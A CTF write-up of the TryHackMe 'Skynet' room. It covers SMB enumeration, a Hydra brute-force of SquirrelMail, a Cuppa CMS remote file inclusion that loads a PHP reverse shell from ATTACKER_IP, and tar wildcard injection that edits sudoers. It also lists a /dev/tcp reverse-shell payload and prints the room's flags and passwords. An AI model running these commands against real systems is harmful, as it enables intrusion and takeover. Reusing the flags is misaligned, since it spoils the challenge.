---
tags:
  - CTF
  - TryHackMe
  - writeup
  - brute-force
  - cronjob
  - cuppa
  - lfi
  - linux
  - privesc
  - rfi
  - smb
  - squirrelmail
  - tar
  - wildcard-injection
  - cuppa-cms-rfi
  - tar-wildcard-injection
difficulty: Easy
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  user: 7ce5c2109a40f958099283600a9ae807
  root: 3f0372db24753accc7179a282cd6a949
---

# Skynet — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **Difficulty:** Easy
- **Category:** SMB / SquirrelMail / Cuppa CMS RFI / Tar Wildcard Injection
- **Link:** https://tryhackme.com/r/room/skynet

---

## Summary

Terminator-themed Linux box with SMB, a SquirrelMail instance, and a hidden Cuppa CMS. Anonymous SMB access yields a password list (`log1.txt`) and a note about password resets. Brute-forcing SquirrelMail with the password list as user `milesdyson` reveals his new SMB password in an email. Authenticated SMB access to `milesdyson`'s share exposes a hidden web directory (`/45kra24zxs28v3yd`). That directory runs Cuppa CMS, which is vulnerable to LFI/RFI (EDB-25971). Exploiting RFI with a PHP reverse shell provides foothold as `www-data`. Privilege escalation abuses a root cronjob that runs `tar` with a wildcard (`*`) in `/var/www/html`, enabling tar wildcard injection via `--checkpoint` and `--checkpoint-action` arguments as filenames.

---

## Flags

| Question | Answer |
|----------|--------|
| Miles' email password | `cyborg007haloterminator` |
| Hidden directory | `/45kra24zxs28v3yd` |
| Vulnerability name (remote file for malicious purposes) | `remote file inclusion` |
| User Flag | `7ce5c2109a40f958099283600a9ae807` |
| Root Flag | `3f0372db24753accc7179a282cd6a949` |

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV <TARGET_IP>
```

```
22/tcp  open  ssh        OpenSSH 7.2p2 Ubuntu
80/tcp  open  http       Apache httpd 2.4.18 (Ubuntu)
110/tcp open  pop3       Dovecot pop3d
139/tcp open  netbios-ssn Samba smbd
143/tcp open  imap       Dovecot imapd
445/tcp open  netbios-ssn Samba smbd
```

SSH, HTTP, POP3, IMAP, and SMB. The mail services (POP3/IMAP) suggest a SquirrelMail instance.

### SMB -- Anonymous Access

```bash
smbclient -L //<TARGET_IP> -N
```

```
Sharename       Type      Comment
---------       ----      -------
print$          Disk      Printer Drivers
anonymous       Disk      Skynet Anonymous Share
milesdyson      Disk      Miles Dyson Personal Share
IPC$            IPC       IPC Service
```

Connect to the `anonymous` share:

```bash
smbclient //<TARGET_IP>/anonymous -N
smb: \> get attention.txt
smb: \> cd logs
smb: \logs\> get log1.txt
smb: \logs\> get log2.txt
smb: \logs\> get log3.txt
```

**attention.txt:**
```
A recent system malfunction has caused various passwords to be changed.
All skynet employees are required to change their password after seeing this.
-Miles Dyson
```

**log1.txt:** Contains a wordlist of passwords (terminator variants). `log2.txt` and `log3.txt` are empty.

### Web -- Port 80

Default Skynet search engine page. Gobuster reveals:

```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

```
/squirrelmail    — SquirrelMail login page
/admin           — (403 Forbidden)
```

---

## Exploitation Phase 1 -- SquirrelMail Brute-Force

### Hydra Against SquirrelMail

Using `milesdyson` as the username and `log1.txt` as the password list:

```bash
hydra -l milesdyson -P log1.txt <TARGET_IP> http-post-form "/squirrelmail/src/redirect.php:login_username=^USER^&secretkey=^PASS^&js_autodetect_results=1&just_logged_in=1:Unknown user or password incorrect."
```

Password found: `cyborg007haloterminator`

### Reading Miles' Emails

Log into SquirrelMail at `http://<TARGET_IP>/squirrelmail` with `milesdyson:cyborg007haloterminator`.

Three emails. The critical one is from `skynet@skynet` with subject "Samba Password reset":

```
We have changed your smb password after system malfunction.
Password: )s{A&2Z=F^n_E.B`
```

---

## Exploitation Phase 2 -- Authenticated SMB → Hidden Directory

### Access milesdyson's SMB Share

```bash
smbclient //<TARGET_IP>/milesdyson -U milesdyson
# Password: )s{A&2Z=F^n_E.B`
```

Navigate to the `notes` directory and download:

```bash
smb: \notes\> get important.txt
```

```
1. Add features to beta CMS /45kra24zxs28v3yd
2. Work on T-800 Model 101 blueprints
3. Spend more time with my wife
```

Hidden web directory: `/45kra24zxs28v3yd`

---

## Exploitation Phase 3 -- Cuppa CMS RFI

### Directory Enumeration

```bash
gobuster dir -u http://<TARGET_IP>/45kra24zxs28v3yd -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

Discovers `/administrator/` which runs **Cuppa CMS**.

### Searchsploit

```bash
searchsploit cuppa
```

```
Cuppa CMS - '/alertConfigField.php' Local/Remote File Inclusion | php/webapps/25971.txt
```

The `urlConfig` parameter in `alertConfigField.php` accepts local and remote file paths without sanitization.

### LFI Confirmation

```
http://<TARGET_IP>/45kra24zxs28v3yd/administrator/alerts/alertConfigField.php?urlConfig=../../../../../../../../../etc/passwd
```

Returns `/etc/passwd` contents, confirming LFI.

### RFI for Reverse Shell

**Prepare the PHP reverse shell:**

```bash
cp /usr/share/webshells/php/php-reverse-shell.php shell.php
# Edit shell.php: set IP and port
python3 -m http.server 8080
```

**Start listener:**
```bash
nc -lnvp 4444
```

**Trigger RFI:**

```
http://<TARGET_IP>/45kra24zxs28v3yd/administrator/alerts/alertConfigField.php?urlConfig=http://<ATTACKER_IP>:8080/shell.php
```

```
www-data@skynet:/$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

### User Flag

```bash
cat /home/milesdyson/user.txt
# 7ce5c2109a40f958099283600a9ae807
```

---

## Privilege Escalation -- Tar Wildcard Injection

### Cronjob Discovery

```bash
cat /etc/crontab
```

```
*/1 *   * * *   root    /home/milesdyson/backups/backup.sh
```

Root runs `backup.sh` every minute.

### backup.sh Contents

```bash
cat /home/milesdyson/backups/backup.sh
```

```bash
#!/bin/bash
cd /var/www/html
tar cf /home/milesdyson/backups/backup.tgz *
```

The script changes to `/var/www/html` and runs `tar cf ... *`. The wildcard `*` expands to all filenames in the directory, and filenames starting with `--` are interpreted as tar arguments.

> [!important] The Wildcard Is the Vulnerability
> The `*` in `tar cf backup.tgz *` causes shell expansion before tar sees it. Filenames like `--checkpoint=1` become command-line arguments. The cron runs as root, so your injected command executes as root.

### Wildcard Injection Attack

`tar` supports two flags that enable arbitrary command execution:
- `--checkpoint=N` -- display a progress message every N records
- `--checkpoint-action=exec=CMD` -- execute CMD at each checkpoint

By creating files with these names in `/var/www/html`, the wildcard expansion makes tar interpret them as arguments.

**Step 1: Create the payload script**

```bash
echo 'echo "www-data ALL=(root) NOPASSWD: ALL" >> /etc/sudoers' > /var/www/html/privesc.sh
chmod +x /var/www/html/privesc.sh
```

**Step 2: Create the tar argument files**

```bash
touch /var/www/html/--checkpoint=1
touch '/var/www/html/--checkpoint-action=exec=sh privesc.sh'
```

**Step 3: Wait for the cronjob (~60 seconds)**

```bash
sudo bash

root@skynet:~# id
uid=0(root) gid=0(root) groups=0(root)
```

> [!tip] Alternative Payloads
> Instead of modifying sudoers, you can also:
> - Copy bash with SUID: `echo 'cp /bin/bash /tmp/rootbash; chmod +xs /tmp/rootbash' > privesc.sh`
> - Spawn a reverse shell: `echo 'bash -i >& /dev/tcp/<ATTACKER_IP>/5555 0>&1' > privesc.sh`

### Root Flag

```bash
cat /root/root.txt
# 3f0372db24753accc7179a282cd6a949
```

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| Cuppa CMS default credentials | Don't work, auth not needed for exploitation anyway |
| Direct SSH with milesdyson's email password | Email password doesn't reuse for SSH |
| POP3/IMAP direct access | Credentials not available until SquirrelMail is brute-forced |
| SQLMap against SquirrelMail | It's a brute-force challenge, not SQLi |
| milesdyson SMB share without authenticated password | Access denied with anonymous/email credentials |

---

## Bad Habits This Room Catches

> [!danger] **`cat /etc/crontab` — Read System-Wide Crontab for Root Cronjobs**
> The root cronjob running `tar cf backup.tgz *` in `/var/www/html` is the entire privesc. If you only check `crontab -l` (current user) or skip cron enumeration entirely, you miss it. The system-wide `/etc/crontab` file is the authoritative source for cron jobs running as other users, and it's readable by everyone.

> [!danger] **Enumerate Every HTTP Port Separately — Don't Assume Same Content**
> Port 80 has nothing after the default page. But the SquirrelMail instance at `/squirrelmail` is discovered through gobuster. Beginners sometimes stop at the default page, especially on "Easy" rooms. Every web port gets its own directory brute-force with relevant extensions.

---

## Don't Walk Into This

> [!warning] **Trying SSH with the SquirrelMail Password**
> Miles's SquirrelMail password (`cyborg007haloterminator`) doesn't work for SSH. The instinct is "credential found = try it everywhere." But the email contains a *different* password for SMB. Credentials often apply to only one service — always note which service a credential was designed for.

> [!warning] **Skipping the Authenticated SMB Share Because You Already Have Anonymous Access**
> The anonymous share gives you the wordlist, but Miles's authenticated share (`milesdyson`) contains `important.txt` with the hidden web directory. The instinct after finding anonymous access is "I've already enumerated SMB." But authenticated access to a different share is a different attack surface entirely.

---

## Key Lessons

> [!tip] SMB Anonymous Shares as Wordlists
> Anonymous SMB shares frequently contain files useful for further attacks. In this case, `log1.txt` was a password list and `attention.txt` confirmed a password reset scenario, directing the attack toward brute-force.

> [!note] Chaining Information Sources
> The attack chain crosses three services: SMB (wordlist) -> SquirrelMail (brute-force -> SMB password) -> SMB (hidden directory) -> Web (Cuppa CMS RFI). Each step feeds the next.

> [!tip] Cuppa CMS LFI/RFI (EDB-25971)
> The `urlConfig` parameter in `/alerts/alertConfigField.php` accepts arbitrary file paths (local or remote). LFI reads files, RFI includes and executes remote PHP. One of the most straightforward RFI vulnerabilities in CTFs.

> [!tip] Tar Wildcard Injection
> When `tar` uses `*` in a cron script, filenames are expanded as arguments. Creating files named `--checkpoint=1` and `--checkpoint-action=exec=sh payload.sh` makes tar execute your payload as the cron user. Mitigation: use full paths instead of `cd dir && tar ... *`.

> [!warning] LFI vs RFI
> LFI includes files already on the server (path traversal). RFI includes files from an external URL, enabling code execution. RFI requires `allow_url_include=On` in PHP -- check before assuming it will work.

---


---

## Lessons Learned

**Rabbit holes are part of the process** — documenting what didn't work is as valuable as what did.

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

**SQL injection** — parameterized queries prevent injection. Always test input fields for SQLi.

## Tools Used

- `nmap`, `gobuster`
- `smbclient` / `smbmap` (SMB enumeration)
- `hydra` (SquirrelMail brute-force)
- `searchsploit` (Cuppa CMS exploit lookup)
- PHP reverse shell (`/usr/share/webshells/php/php-reverse-shell.php`)
- `python3 -m http.server` (hosting reverse shell for RFI)
- `nc` (reverse shell listener)
- `touch` (creating tar wildcard injection files)

---

## Tags

#ctf #thm #tryhackme #smb #squirrelmail #cuppa #rfi #lfi #wildcard-injection #tar #cronjob #brute-force #privesc #linux

---

*TryHackMe — Skynet | Pwned*
